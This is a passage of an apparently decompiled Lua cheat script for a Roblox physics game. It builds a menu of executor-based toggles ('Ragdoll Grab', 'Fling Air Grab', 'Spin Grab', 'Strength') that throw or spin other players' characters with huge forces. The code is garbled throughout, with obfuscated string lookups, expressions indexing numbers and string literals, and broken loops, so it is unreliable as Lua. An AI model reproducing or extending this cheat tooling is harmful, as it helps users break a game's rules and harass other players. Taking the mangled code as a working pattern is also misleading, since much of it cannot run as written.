                                v12 = Instance.new("BodyVelocity");
                                
                                v12.Parent = r135;
                                v12.MaxForce = Vector3.new(0, math.huge, 0);
                                v12.Velocity = Vector3.new(0, 1000, 0);
                                
                                Y = X.GetChildren;
                                b = Y[2];
                                f = Y[3];
                                
                                for f, Y in pairs(Y(X)) do
                                    v14 = f;
                                    
                                    if Y.IsA(Y, "BasePart") then
                                        Y.Transparency = 1;
                                        
                                        Y.Size = Vector3.new(0.5, 0.5, 0.5);
                                        Y.CanCollide = false;
                                    end; 
                                end;
                                
                                g = r135;
                                
                                if g.FindFirstChild(g, "Wood") then
                                    g = r135.Wood;
                                    
                                    g.Destroy(g);
                                end;
                                
                                scriptRagdollGrabToy = X;
                                
                                t = g.GenerateGUID(g, false);
                                RAGDOLLGRAB_UNIQUE_ID = t;
                                isRagdollGrabRespawning = false;
                                
                                UpdateRagdollGrabPalletMenu();
                                
                                return;
                            else
                                X.Destroy(X);
                            end;
                        end;
                        
                        task.wait(0.5);
                    end;
                else
                    g = tick() - H > 8;
                end; 
            end;
            
            isRagdollGrabRespawning = false;
            
            return; 
        end;
        DestroyRagdollGrab = function(...)
            if scriptRagdollGrabToy and scriptRagdollGrabToy.Parent then
                pcall(function(...)
                    h = r37;
                    d = h.MenuToys.DestroyToy;
                    
                    d.FireServer(d, scriptRagdollGrabToy);
                    
                    return; 
                end);
                
                task.wait(.1);
            end;
            
            scriptRagdollGrabToy = nil;
            RAGDOLLGRAB_UNIQUE_ID = nil;
            
            return; 
        end;
        StartRagdollGrabMonitor = function(...)
            if ragdollGrabMonitor then
                task.cancel(ragdollGrabMonitor);
            end;
            
            ragdollGrabMonitor = task.spawn(function(...)
                while RagdollGrab do
                    h = "task";
                    
                    Env[h].wait(2);
                    
                    if not scriptRagdollGrabToy or (not scriptRagdollGrabToy.Parent or (not 422408552644.FindFirstChild(422408552644, "ScriptRagdollID") or scriptRagdollGrabToy.ScriptRagdollID.Value ~= RAGDOLLGRAB_UNIQUE_ID)) then
                        scriptRagdollGrabToy = nil;
                        
                        PrepareRagdollGrab();
                    end; 
                end;
                
                return; 
            end);
            
            return; 
        end;
        vm95 = GrabLinesTab;
        
        vm95.CreateToggle(vm95, {
            ["Name"] = "Ragdoll Grab  <font face=\"GothamBlack\" color=\"rgb(240,184,111)\">PALLET</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "RagdollGrabToggle",
            ["Callback"] = function(arg1_78, ...)
                h = arg1_78;
                RagdollGrab = h;
                
                if h then
                    task.wait(.2);
                    
                    PrepareRagdollGrab();
                    
                    StartRagdollGrabMonitor();
                else
                    DestroyRagdollGrab();
                    
                    if ragdollGrabMonitor then
                        task.cancel(ragdollGrabMonitor);
                        
                        ragdollGrabMonitor = nil;
                    end;
                    
                    return;
                end; 
            end
        });
        
        vm95 = Workspace.ChildAdded;
        
        vm95.Connect(vm95, function(arg1_79, ...)
            h = arg1_79;
            
            if RagdollGrab and h.Name == "GrabParts" then
                d = task.wait;
                
                d(.05);
                
                e = h.FindFirstChild(h, "GrabPart");
                g = e;
                e = g and e.FindFirstChild(e, "WeldConstraint");
                
                if e then
                    g = e.Part1;
                end;
                
                if e then
                    v1 = e.Part1.Parent;
                    
                    u = v1.FindFirstChild(v1, "Head");
                    d = BackPack;
                    v2 = d.FindFirstChild(d, "RagdollGrab");
                    
                    if u then
                        if v2 then
                            
                            v9 = v2.FindFirstChild(v2, "SoundPart");
                        end;
                        
                        g = v2;
                        d = BackPack;
                    end;
                    
                    if u then
                        firetouchinterest(v2.SoundPart, u, 0);
                        
                        task.wait();
                        
                        firetouchinterest(v2.SoundPart, u, 1);
                    end;
                end;
            end;
            
            return; 
        end);
        
        vm95 = BackPack.ChildAdded;
        
        vm95.Connect(vm95, function(arg1_80, ...)
            h = arg1_80;
            
            if not RagdollGrab then
                return;
            end;
            
            d = task.wait;
            
            d(.05);
            
            if h.FindFirstChild(h, "ScriptRagdollID") and h.ScriptRagdollID.Value == RAGDOLLGRAB_UNIQUE_ID then
                d = arg1_80;
                scriptRagdollGrabToy = d;
                
                UpdateRagdollGrabPalletMenu();
            end;
            
            return; 
        end);
        
        vm95 = BackPack.ChildRemoved;
        
        vm95.Connect(vm95, function(arg1_81, ...)
            if RagdollGrab and arg1_81 == scriptRagdollGrabToy then
                scriptRagdollGrabToy = nil;
                
                task.wait(0.5);
                
                if RagdollGrab and not scriptRagdollGrabToy then
                    PrepareRagdollGrab();
                end;
            end;
            
            return; 
        end);
        
        r136 = 30;
        r138 = false;
        vm95 = GrabLinesTab;
        
        vm95.CreateToggle(vm95, {
            ["Name"] = "Massless Grab    <font face=\"GothamBlack\" color=\"rgb(0,255,0)\">MASSLESS</font>   <font face=\"GothamBlack\" color=\"rgb(255,255,255)\">(PLAYER & OBJECT)</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "Toggle1",
            ["Callback"] = function(arg1_82, ...)
                h = arg1_82;
                r138 = h;
                
                if h then
                    g = workspace.ChildAdded;
                    
                    r137 = g.Connect(g, function(arg1_83, ...)
                        h = arg1_83;
                        v1 = h.Name;
                        
                        if v1 ~= "GrabParts" or not r138 then
                            return;
                        end;
                        
                        task.wait(.1);
                        
                        if not h.Parent then
                            return;
                        end;
                        
                        e = h.FindFirstChild(h, "DragPart");
                        
                        if e then
                            g = e.FindFirstChild(e, "AlignPosition") and d.FindFirstChild(d, "AlignOrientation");
                            d = d;
                        end;
                        
                        if e then
                            e.AlignPosition.Responsiveness = r136;
                            e.AlignPosition.MaxForce = math.huge;
                            e.AlignPosition.MaxVelocity = math.huge;
                            e.AlignOrientation.Responsiveness = r136;
                            e.AlignOrientation.MaxTorque = math.huge;
                        end;
                        
                        return; 
                    end);
                else
                    if r137 then
                        g = r137;
                        
                        g.Disconnect(g);
                    end;
                    
                    return;
                end; 
            end
        });
        
        vm95 = GrabLinesTab;
        
        vm95.CreateInput(vm95, {
            ["Name"] = "Massless Sense",
            ["CurrentValue"] = tostring(r136),
            ["PlaceholderText"] = "Enter sense value",
            ["RemoveTextAfterFocusLost"] = false,
            ["Flag"] = "MasslessSenseInput",
            ["Callback"] = function(arg1_84, ...)
                d = tonumber;
                
                e = d(arg1_84);
                
                if e then
                    g = e > 0;
                end;
                
                if e then
                    d = e;
                    r136 = d;
                end;
                
                return; 
            end
        });
        
        r139 = false;
        r140 = .1;
        vm95 = GrabLinesTab;
        
        vm95.CreateToggle(vm95, {
            ["Name"] = "Crazy Grab\t\t<font face=\"GothamBlack\" color=\"rgb(150,0,255)\">CRAZY</font>\t<font face=\"GothamBlack\" color=\"rgb(255,255,255)\">(PLAYER)</font>",
            ["CurrentValue"] = false,
            ["Callback"] = function(arg1_85, ...)
                if arg1_85 then
                    if r139 then
                        return;
                    end;
                    
                    r139 = true;
                    
                    task.spawn(function(...)
                        while r139 do
                            pcall(function(...)
                                d = workspace;
                                v1 = r15;
                                h = "GrabParts";
                                
                                h = d.FindFirstChild(d, h);
                                e = h and h.FindFirstChild(h, "GrabPart");
                                v1 = e and e.FindFirstChild(e, "WeldConstraint");
                                
                                v2[1] = v1 and v1.Part1; 
                            end);
                            
                            v1 = r15;
                            
                            task.wait(); 
                        end;
                        
                        return; 
                    end);
                else
                    r139 = false;
                end;
                
                return; 
            end
        });
        
        getgenv().FlingGrabConnection = nil;
        
        vm95 = GrabLinesTab;
        
        vm95.CreateToggle(vm95, {
            ["Name"] = "Fling Air Grab\t  <font face=\"GothamBlack\" color=\"rgb(0,255,255)\">FLING</font>\t<font face=\"GothamBlack\" color=\"rgb(255,255,255)\">(PLAYER)</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "ToggleFlingGrab",
            ["Callback"] = function(arg1_86, ...)
                if getgenv().FlingGrabConnection then
                    d = getgenv().FlingGrabConnection;
                    
                    d.Disconnect(d);
                    
                    getgenv().FlingGrabConnection = nil;
                end;
                
                GetGrabbedCharacter = function(...)
                    d = workspace;
                    
                    h = d.FindFirstChild(d, "GrabParts");
                    
                    if not h then
                        return nil;
                    end;
                    
                    e = h.FindFirstChild(h, "GrabPart");
                    
                    if not e then
                        return nil;
                    end;
                    
                    v1 = e.FindFirstChild(e, "WeldConstraint") or e.FindFirstChild(e, "Weld");
                    d = not v1;
                    
                    if d then
                        return nil;
                    end;
                    
                    d = d;
                    
                    return v1.Part1 and v1.Part1.Parent or nil; 
                end;
                
                if not arg1_86 then
                    return;
                end;
                
                e = r25.Heartbeat;
                
                getgenv().FlingGrabConnection = e.Connect(e, function(...)
                    
                    h = GetGrabbedCharacter();
                    
                    if h then
                        u = r16;
                        
                        g = h.FindFirstChild(h, "HumanoidRootPart");
                    end;
                    
                    if h then
                        
                        u = r15("\xa9\x8fAc\xd5\xdd\x96\xbd\xd0/\x96V\xf5\x94\xb7\x94", 1378253750913);
                        
                        h[r16[u]].Velocity = Vector3.new(0, 500, 0);
                    end;
                    
                    return; 
                end);
                
                return; 
            end
        });
        
        r141 = false;
        r142 = 5;
        r143 = {};
        vm95 = GrabLinesTab;
        
        vm95.CreateToggle(vm95, {
            ["Name"] = "Spin Grab    <font face=\"GothamBlack\" color=\"rgb(108,76,0)\">SPIN</font>   <font face=\"GothamBlack\" color=\"rgb(255,255,255)\">(PLAYER & OBJECT)</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "SpinTogglePermanent",
            ["Callback"] = function(arg1_87, ...)
                h = arg1_87;
                r141 = h;
                
                if h then
                    task.spawn(function(...)
                        while r141 do
                            pcall(function(...)
                                d = workspace;
                                v1 = r15;
                                h = "GrabParts";
                                
                                h = d.FindFirstChild(d, h);
                                
                                if h then
                                    
                                    e = h.FindFirstChild(h, "GrabPart");
                                    
                                    if e then
                                        v9 = "\xda\x17\xf7\x9f&\x99~o\xaa{9\xb9\x85J";
                                        
                                        v1 = e.FindFirstChild(e, r16[r15(v9, 6594192690174)]);
                                        
                                        if v1 then
                                            g = v1.Part1;
                                        end;
                                        
                                        if v1 then
                                            v9 = v1.Part1.Name == "SoundPart";
                                            
                                            e.FindFirstChild(e, r16[v2]);
                                            
                                            u = v9 and v1.Part1 or v9.FindFirstChild(v9, "SoundPart");
                                            
                                            if u then
                                                g = not r143[u];
                                            end;
                                            
                                            if u then
                                                r143[u] = true;
                                                
                                                if not u.FindFirstChild(u, "BodyGyro") then
                                                    
                                                    v2 = Instance.new("BodyGyro");
                                                    
                                                    v2.P = 15000;
                                                    v2.D = 200;
                                                    v2.MaxTorque = Vector3.new(5000000, 5000000, 5000000);
                                                    v2.CFrame = u.CFrame;
                                                    v2.Parent = u;
                                                end;
                                            end;
                                        end;
                                    end;
                                end;
                                
                                u = r143;
                                u = ("\xd3\xe5}\x96\x07\\\x12up")[1];
                                
                                for v1, v9 in u, pairs(u) do
                                    if v1 then
                                        d = pairs;
                                        v4 = v1.Parent and v1.FindFirstChild(v1, "BodyGyro");
                                    end;
                                    
                                    if v1 then
                                        v1.BodyGyro.CFrame = v1.BodyGyro.CFrame * CFrame.Angles(0, math.rad(r142), 0);
                                    end; 
                                end;
                                
                                return; 
                            end);
                            
                            v1 = r15;
                            
                            task.wait(); 
                        end;
                        
                        return; 
                    end);
                else
                    r143 = {};
                end;
                
                return; 
            end
        });
        
        vm95 = GrabLinesTab;
        
        vm95.CreateInput(vm95, {
            ["Name"] = "Spin Speed",
            ["CurrentValue"] = tostring(r142),
            ["PlaceholderText"] = "Enter spin speed",
            ["RemoveTextAfterFocusLost"] = false,
            ["Flag"] = "SpinSpeedInput",
            ["Callback"] = function(arg1_88, ...)
                d = tonumber;
                
                e = d(arg1_88);
                
                if e then
                    g = e > 0;
                end;
                
                if e then
                    d = e;
                    r142 = d;
                end;
                
                return; 
            end
        });
        
        r144 = 10;
        r145 = false;
        CamPart = Instance.new("Part");
        CamPart.Size = Vector3.new(1, 1, 1);
        CamPart.Anchored = false;
        CamPart.CanCollide = false;
        CamPart.Transparency = 1;
        CamPart.Parent = Workspace;
        Vel = Instance.new("BodyVelocity");
        Vel.MaxForce = Vector3.new(1000000000, 1000000000, 1000000000);
        Vel.Parent = CamPart;
        
        vm86 = r26;
        Gui = Instance.new("ScreenGui", vm86.WaitForChild(vm86, "PlayerGui"));
        
        Gui.ResetOnSpawn = false;
        
        r146 = {};
        r147 = false;
        Btn = function(arg1_89, arg2_89, arg3_89, ...)
            r148 = arg3_89;
            
            if not r145 then
                return;
            end;
            
            u = Instance.new("TextButton", Gui);
            u.Size = UDim2.new(0, 100, 0, 50);
            
            g = arg2_89;
            
            u.Position = g;
            
            g = arg1_89;
            
            u.Text = g;
            u.BackgroundColor3 = Color3.fromRGB(40, 40, 40);
            u.TextColor3 = Color3.new(1, 1, 1);
            u.Font = Enum.Font.SourceSansBold;
            u.TextSize = 20;
            u.AutoButtonColor = true;
            
            r149 = false;
            r150 = true;
            d = u.MouseButton1Down;
            
            d.Connect(d, function(...)
                if not r145 then
                    return;
                end;
                
                r149 = true;
                r150 = true;
                v4 = "\x15\x94\x00Q";
                
                coroutine[r16[r15(v4, 15957050055942)]](function(...)
                    v1 = r149;
                    d = r15.InputBegan;
                    
                    r16 = d.Connect(d, function(arg1_90, ...)
                        h = arg1_90;
                        d = h.UserInputType == Enum.UserInputType.MouseButton2;
                        
                        if d then
                            
                            e = Instance.new("BodyVelocity");
                            e.MaxForce = Vector3.new(math.huge, math.huge, math.huge);
                            e.Velocity = camera.CFrame.LookVector * B[o[7]];
                            e.Parent = B[o[8]];
                            
                            d = B[o[9]];
                            
                            d.AddItem(d, e, 1);
                        end;
                        
                        return; 
                    end);
                    
                    return; 
                end)();
                
                return; 
            end);
            
            d = u.MouseButton1Up;
            
            d.Connect(d, function(...)
                if not B[vm3] then
                    return;
                end;
                
                r149 = false;
                
                r148(false);
                
                return; 
            end);
            table.insert(r146, u);
            
            return; 
        end;
        UI = function(...)
            if r147 or not r145 then
                return;
            end;
            
            d = r26.PlayerGui;
            
            g = d.WaitForChild(d, "ContextActionGui");
            h = g.WaitForChild(g, "ContextButtonFrame");
            d = #h.GetChildren(h) >= 5;
            
            task.wait();
            
            if #h.GetChildren(h) >= 5 then
                
                e = h.GetChildren(h);
                
                if e[5] and e[4] then
                    Btn("Front", e[5].Position, function(arg1_91, ...)
                        h = arg1_91;
                        
                        if h then
                            g = r145;
                        end;
                        
                        if h then
                            v9 = "$\xdb_\x97\xd8";
                            
                            r144 = math[r16[r15(v9, 16990804696807)]](r144 + 10, 10, 500);
                        end;
                        
                        return; 
                    end);
                    Btn("Back", e[4].Position, function(arg1_92, ...)
                        h = arg1_92;
                        
                        if h then
                            g = r145;
                        end;
                        
                        if h then
                            v9 = "3\xda\xf7\n\xb6";
                            
                            r144 = math[r16[r15(v9, 25203241250264)]](r144 - 10, 5, 500);
                        end;
                        
                        return; 
                    end);
                    
                    e[4].Parent = nil;
                    e[5].Parent = nil;
                    
                    r147 = true;
                end;
                
                return;
            end; 
        end;
        Reset = function(...)
            d = Gui;
            
            d.ClearAllChildren(d);
            table.clear(r146);
            
            r147 = false;
            
            return; 
        end;
        Hide = function(arg1_93, ...)
            h = arg1_93;
            
            if not r145 then
                return;
            end;
            
            v2 = h.GetDescendants;
            u = {
                v2(h)
            };
            v1 = v2[3];
            e = v2[2];
            
            for v1, v9 in pairs(k("pairs")) do
                v2 = v1;
                
                if v9.IsA(v9, "BasePart") and v9.Name ~= "HumanoidRootPart" then
                    H = v9.GetChildren;
                    
                    v9.Transparency = 0;
                    
                    v4 = H[1];
                    j = H[2];
                    
                    for R, H in pairs(H(v9)) do
                        P = R;
                        
                        if H.IsA(H, "Decal") then
                            H.Transparency = 0;
                        end; 
                    end;
                else
                    if v9.IsA(v9, "Accessory") then
                        
                        v4 = v9.FindFirstChild(v9, "Handle");
                        
                        if v4 then
                            v4.Transparency = 0;
                        end;
                    end;
                end; 
            end;
            
            return; 
        end;
        Cam = function(...)
            if not r145 then
                return;
            end;
            
            h = camera.CFrame.LookVector;
            v1 = humanoidRootPart.Position + h * r144 + Vector3.new(0, 20, 0);
            u = CamPart.Position;
            
            CamPart.Position = u.Lerp(u, v1, 0.25);
            Vel.Velocity = (v1 - CamPart.Position) * 10;
            
            u = camera.CFrame;
            camera.CFrame = u.Lerp(u, CFrame.new(CamPart.Position, CamPart.Position + h), 0.25);
            
            return; 
        end;
        vm95 = r38;
        vm13 = vm95.GetPropertyChangedSignal(vm95, "Parent");
        
        vm13.Connect(vm13, function(...)
            if r145 then
                Hide(r38);
                
                camera.CameraSubject = humanoid;
                camera.CameraType = Enum.CameraType.Custom;
                
                if not r147 then
                    UI();
                end;
            end;
            
            return; 
        end);
        
        vm95 = r25.Heartbeat;
        
        vm95.Connect(vm95, function(...)
            if r145 then
                Cam();
                
                g = Workspace;
                
                if not g.FindFirstChild(g, "GrabParts") then
                    r144 = 10;
                end;
            end;
            
            return; 
        end);
        
        r151 = 1000;
        r152 = false;
        
        local function r155(...)
            r152 = false;
            
            if r153 then
                g = r153;
                
                g.Disconnect(g);
            end;
            
            if r154 then
                h = r154;
                
                h.Disconnect(h);
            end;
            
            return; 
        end;
        
        local function r156(...)
            h = r26.Character;
            
            if not h then
                return;
            end;
            
            h.WaitForChild(h, "HumanoidRootPart");
            
            d = Workspace.ChildAdded;
            r153 = d.Connect(d, function(arg1_94, ...)
                r157 = arg1_94;
                
                if not r152 then
                    return;
                end;
                
                e = r157;
                
                if e.Name == "GrabParts" then
                    d = r157;
                    
                    r158 = d.FindFirstChild(d, "GrabPart");
                    v1 = r158;
                    r158 = v1 and v1.FindFirstChild(v1, "WeldConstraint");
                    u = r158;
                    r158 = u and r158.Part1;
                    
                    if r158 then
                        d = r157;
                        
                        u = d.GetPropertyChangedSignal(d, "Parent");
                        
                        u.Connect(u, function(...)
                            v2 = r16;
                            
                            if not r157.Parent and r152 then
                                d = r154;
                                
                                if d then
                                    d = r154;
                                    
                                    d.Disconnect(d);
                                end;
                            end; 
                        end);
                    end;
                end;
                
                return; 
            end);
            
            return; 
        end;
        
        r159 = false;
        
        local function r161(...)
            r159 = false;
            
            if r160 then
                g = r160;
                
                g.Disconnect(g);
            end;
            
            return; 
        end;
        
        local function r162(...)
            d = Workspace.ChildAdded;
            
            r160 = d.Connect(d, function(arg1_95, ...)
                h = 175;
                
                B[h] = arg1_95;
                
                if not r159 then
                    return;
                end;
                
                if B[h].Name == "GrabParts" then
                    d = B[h];
                    
                    r163 = d.FindFirstChild(d, "GrabPart");
                    v1 = r163;
                    r163 = v1 and v1.FindFirstChild(v1, "WeldConstraint");
                    u = r163;
                    r163 = u and r163.Part1;
                    
                    if r163 then
                        d = B[h];
                        
                        u = d.GetPropertyChangedSignal(d, "Parent");
                        
                        u.Connect(u, function(...)
                            v2 = r16;
                            
                            if not B[h].Parent and r159 then
                                
                                h = Instance.new("BodyVelocity");
                                h.MaxForce = Vector3.new(math.huge, math.huge, math.huge);
                                h.Velocity = camera.CFrame.LookVector * r151;
                                h.Parent = r163;
                                
                                d = r36;
                                
                                d.AddItem(d, h, 1);
                            end;
                            
                            return; 
                        end);
                    end;
                end;
                
                return; 
            end);
            
            return; 
        end;
        
        vm92 = GrabLinesTab;
        
        vm92.CreateSection(vm92, "Stregth");
        
        vm92 = GrabLinesTab;
        
        vm92.CreateToggle(vm92, {
            ["Name"] = "Strength (PC)  <font face=\"GothamBlack\" color=\"rgb(255, 255, 255)\">(PLAYER & OBJECT)</font>    <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>\t<font face=\"GothamBlack\" color=\"rgb(255,0,50)\">POWER</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "StrengthPC",
            ["Callback"] = function(arg1_96, ...)
                if not arg1_96 then
                    r155();
                    
                    return;
                end;
                
                r152 = true;
                
                r156();
                
                return; 
            end
        });
        
        vm92 = GrabLinesTab;
        
        vm92.CreateToggle(vm92, {
            ["Name"] = "Strength (Mobile)  <font face=\"GothamBlack\" color=\"rgb(255, 255, 255)\">(PLAYER & OBJECT)</font>    <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>\t<font face=\"GothamBlack\" color=\"rgb(255,255,0)\">POWER</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "StrengthMobile",
            ["Callback"] = function(arg1_97, ...)
                if not arg1_97 then
                    r161();
                    
                    return;
                end;
                
                r159 = true;
                
                r162();
                
                return; 
            end
        });
        
        vm92 = GrabLinesTab;
        
        vm92.CreateSlider(vm92, {
            ["Name"] = "Strength Force",
            ["Range"] = {
                100,
                10000
            },
            ["Increment"] = 100,
            ["Suffix"] = "Force",
            ["CurrentValue"] = 1000,
            ["Flag"] = "StrengthForce",
            ["Callback"] = function(arg1_98, ...)
                r151 = arg1_98;
                
                return; 
            end
        });
        
        anchoredParts = {};
        anchoredConnections = {};
        compiledGroups = {};
        compileConnections = {};
        renderSteppedConnections = {};
        groupBillboardGuis = {};
        partHighlights = {};
        selectedGroupIndex = 1;
        GroupDropdown = nil;
        
        local function r47(arg1_99, ...)
            h = arg1_99;
            v1 = 143[3];
            e = 143[2];
            u = "ipairs";
            
            for v1, v9 in ipairs(h) do
                v2 = v1;
                
                if v9 then
                    v9.Disconnect(v9);
                end; 
            end;
            
            table.clear(h);
            
            return; 
        end;
        
        getHighlight = function(arg1_100, ...)
            u = r16;
            h = arg1_100;
            
            e = h.FindFirstChild(h, "Highlight");
            
            if e then
                return e;
            else
                u = h.Parent;
                g = u and u.FindFirstChild(u, "Highlight");
                d = d;
            end; 
        end;
        FindFirstAncestorOfType = function(arg1_101, arg2_101, ...)
            v1 = arg1_101.Parent;
            
            while v1 do
                if v1.IsA(v1, arg2_101) then
                    return v1;
                else
                    v1 = v1.Parent;
                end; 
            end;
            
            return nil; 
        end;
        createHighlight = function(arg1_102, ...)
            
            e = Instance.new("Highlight");
            
            e.DepthMode = Enum.HighlightDepthMode.Occluded;
            e.FillTransparency = 1;
            e.Name = "Highlight";
            e.OutlineColor = Color3.new(0, 0, 1);
            e.OutlineTransparency = 0;
            e.Parent = arg1_102;
            
            return e; 
        end;
        rmGroupBillboard = function(arg1_103, ...)
            h = arg1_103;
            
            if groupBillboardGuis[h] then
                d = groupBillboardGuis[h];
                
                d.Destroy(d);
                
                groupBillboardGuis[h] = nil;
            end;
            
            return; 
        end;
        mkGroupBillboard = function(arg1_104, arg2_104, arg3_104, ...)
            e = arg2_104;
            
            rmGroupBillboard(e);
            
            u = Instance.new("BillboardGui");
            g = arg1_104;
            
            u.Adornee = g;
            u.Size = UDim2.new(0, 120, 0, 60);
            u.AlwaysOnTop = true;
            u.StudsOffset = Vector3.new(0, 3, 0);
            u.Parent = v8;
            v2 = Instance.new("TextLabel");
            v2.Size = UDim2.new(1, 0, .6, 0);
            v2.BackgroundTransparency = 1;
            v2.Text = "GROUP " .. e;
            v2.TextColor3 = Color3.new(0, 1, 0);
            v2.TextStrokeTransparency = 0;
            v2.Font = Enum.Font.GothamBold;
            v2.TextScaled = true;
            v2.Parent = u;
            v9 = Instance.new("TextLabel");
            v9.Size = UDim2.new(1, 0, .4, 0);
            v9.Position = UDim2.new(0, 0, .6, 0);
            v9.BackgroundTransparency = 1;
            v9.Text = arg3_104 .. " parts";
            v9.TextColor3 = Color3.new(1, 1, 1);
            v9.TextStrokeTransparency = 0;
            v9.Font = Enum.Font.Gotham;
            v9.TextScaled = true;
            v9.Parent = u;
            
            groupBillboardGuis[e] = u;
            
            return; 
        end;
        updatePartHighlight = function(arg1_105, arg2_105, ...)
            e = arg2_105;
            h = arg1_105;
            
            v1 = getHighlight(h);
            
            if v1 then
                if e then
                    g = e ~= localPlayer.Name;
                end;
                
                if e then
                    
                    v1.OutlineColor = Color3.new(1, 0, 0);
                else
                    
                    v1.OutlineColor = Color3.new(0, 0, 1);
                end;
                
                partHighlights[h] = e;
            end;
            
            return; 
        end;
        onPartOwnerChanged = function(arg1_106, arg2_106, ...)
            h = arg1_106;
            
            if h.Name == "PartOwner" then
                updatePartHighlight(arg2_106, h.Value);
            end;
            
            return; 
        end;
        createBodyMovers = function(arg1_107, arg2_107, arg3_107, ...)
            h = arg1_107;
            v4 = h.GetChildren;
            v9 = {
                v4(h)
            };
            v2 = v4[3];
            u = v4[2];
            
            for v2, j in ipairs(k(g)) do
                v4 = v2;
                
                if j.IsA(j, "BodyPosition") or j.IsA(j, "BodyGyro") then
                    j.Destroy(j);
                end; 
            end;
            
            u = Instance.new("BodyPosition");
            v2 = Instance.new("BodyGyro");
            
            u.P = 15000;
            u.D = 200;
            u.MaxForce = Vector3.new(5000000, 5000000, 5000000);
            
            v9 = arg2_107;
            
            u.Position = v9;
            u.Parent = h;
            v2.P = 15000;
            v2.D = 200;
            v2.MaxTorque = Vector3.new(5000000, 5000000, 5000000);
            
            v9 = arg3_107;
            
            v2.CFrame = v9;
            v2.Parent = h;
            
            return; 
        end;
        anchorGrab = function(...)
            while true do
                pcall(function(...)
                    d = workspace;
                    h = "GrabParts";
                    
                    h = d.FindFirstChild(d, h);
                    
                    if not h then
                        return;
                    end;
                    
                    e = h.FindFirstChild(h, "GrabPart");
                    
                    if not e then
                        return;
                    end;
                    
                    d = e.FindFirstChild(e, "WeldConstraint");
                    v1 = j;
                    
                    if not v1 or not v1.Part1 then
                        return;
                    end;
                    
                    v9 = v1.Part1.Name == "SoundPart";
                    d = d;
                    r164 = v9 and v1.Part1 or v9.FindFirstChild(v9, "SoundPart");
                    
                    if not r164 or workspace.Map then
                        return;
                    end;
                    
                    d = ipairs;
                    j = compiledGroups;
                    j = ("compiledGroups")[1];
                    
                    for v4, P in d(j) do
                        t = "'\ru\x1b\x8b\xca\xfe\xf7\x99\xe1\x02";
                        R = v4;
                        
                        if P[r16[r15(t, 30905210468407)]] == r164 then
                            v2 = true;
                        else
                            t = "group";
                            v12 = P[t];
                            v15 = t[3];
                            
                            for v15, v12 in t[1], ipairs(v12) do
                                H = v15;
                                
                                if v12.part == r164 then
                                    v2 = true;
                                else
                                    
                                end; 
                            end;
                            
                            if false then
                                
                            else
                                
                            end;
                        end; 
                    end;
                    
                    if false then
                        return;
                    end;
                    
                    P = r24;
                    H = {
                        P.GetPlayers(P)
                    };
                    R = P[3];
                    
                    for R, P in P[1], pairs(k(H)) do
                        v9 = R;
                        H = r164;
                        
                        if H.IsDescendantOf(H, P.Character) then
                            return;
                        else
                            
                        end; 
                    end;
                    
                    H = r164;
                    R = H[2];
                    P = H[3];
                    
                    for P, H in pairs(H.GetDescendants(H)) do
                        v4 = P;
                        
                        if table.find(anchoredParts, H) then
                            v9 = false;
                        else
                            
                        end; 
                    end;
                    
                    j = d;
                    
                    if true then
                        v4 = not table.find(anchoredParts, r164);
                    end;
                    
                    d = j;
                    
                    if true then
                        j = d;
                        
                        P = FindFirstAncestorOfType(r164, "Model");
                        v4 = P;
                        
                        if P then
                            d = d;
                            
                            createHighlight(P);
                            
                            table.insert(anchoredParts, r164);
                            
                            j = P.DescendantAdded;
                            b = P.GetDescendants;
                            v12 = {
                                b(P)
                            };
                            H = b[1];
                            N = b[2];
                            
                            for v15, v12 in ipairs(k(v12)) do
                                j = v15;
                                
                                onPartOwnerChanged(v12, r164); 
                            end;
                            
                            table.insert(anchoredConnections, j.Connect(j, function(arg1_108, ...)
                                onPartOwnerChanged(arg1_108, r164);
                                
                                return; 
                            end));
                            
                            v15 = r15(" V\x93\xf7-", 14553793141369);
                            
                            j = FindFirstAncestorOfType(r164, r16[v15]);
                            
                            if j then
                                v4 = j ~= workspace;
                            end;
                            
                            d = d;
                            
                            if j then
                                v15 = j.GetDescendants;
                                N = {
                                    v15(j)
                                };
                                P = v15[2];
                                R = v15[1];
                                
                                for H, N in ipairs(k(N)) do
                                    v4 = H;
                                    d = R;
                                    
                                    if N.IsA(N, "BodyPosition") or N.IsA(N, "BodyGyro") then
                                        N.Destroy(N);
                                    end; 
                                end;
                            else
                                N = r164;
                                H = N[3];
                                
                                for H, N in N[1], ipairs(N.GetChildren(N)) do
                                    v4 = H;
                                    d = R;
                                    
                                    if N.IsA(N, "BodyPosition") or N.IsA(N, "BodyGyro") then
                                        N.Destroy(N);
                                    end; 
                                end;
                                
                                v4 = workspace;
                                
                                while v4.FindFirstChild(v4, "GrabParts") do
                                    task.wait(); 
                                end;
                                
                                createBodyMovers(r164, r164.Position, r164.CFrame);
                                
                                return;
                            end;
                        else
                            v4 = r164;
                        end;
                    end; 
                end);
                
                task.wait(); 
            end;
            
            return; 
        end;
        cleanupAnchoredParts = function(...)
            v1 = anchoredParts;
            v1 = ("anchoredParts")[1];
            
            for e, v2 in ipairs(v1) do
                u = e;
                
                if v2 then
                    v9 = v2.Parent;
                end;
                
                if v2 then
                    
                    d = v2.FindFirstChild(v2, "BodyPosition");
                    
                    if d then
                        d = v2.BodyPosition;
                        
                        d.Destroy(d);
                    end;
                    
                    d = v2.FindFirstChild(v2, "BodyGyro");
                    
                    if d then
                        d = v2.BodyGyro;
                        
                        d.Destroy(d);
                    end;
                    
                    v9 = getHighlight(v2);
                    
                    if v9 then
                        v9.Destroy(v9);
                    end;
                end; 
            end;
            
            r47(anchoredConnections);
            
            table.clear(anchoredParts);
            
            return; 
        end;
        updateBodyMovers = function(arg1_109, ...)
            h = arg1_109;
            u = compiledGroups;
            u = ("compiledGroups")[1];
            
            for v1, v9 in ipairs(u) do
                if v9.primaryPart == h then
                    H = "group";
                    j = H[2];
                    v4 = H[1];
                    
                    for R, H in ipairs(v9[H]) do
                        P = R;
                        
                        if H.part and H.part.Parent then
                            d = H.part;
                            
                            X = d.FindFirstChild(d, "BodyPosition");
                            d = H.part;
                            N = d.FindFirstChild(d, "BodyGyro");
                            
                            if X then
                                X.Position = (h.CFrame * H.offset).Position;
                            end;
                            
                            if N then
                                N.CFrame = h.CFrame * H.offset;
                            end;
                        end; 
                    end;
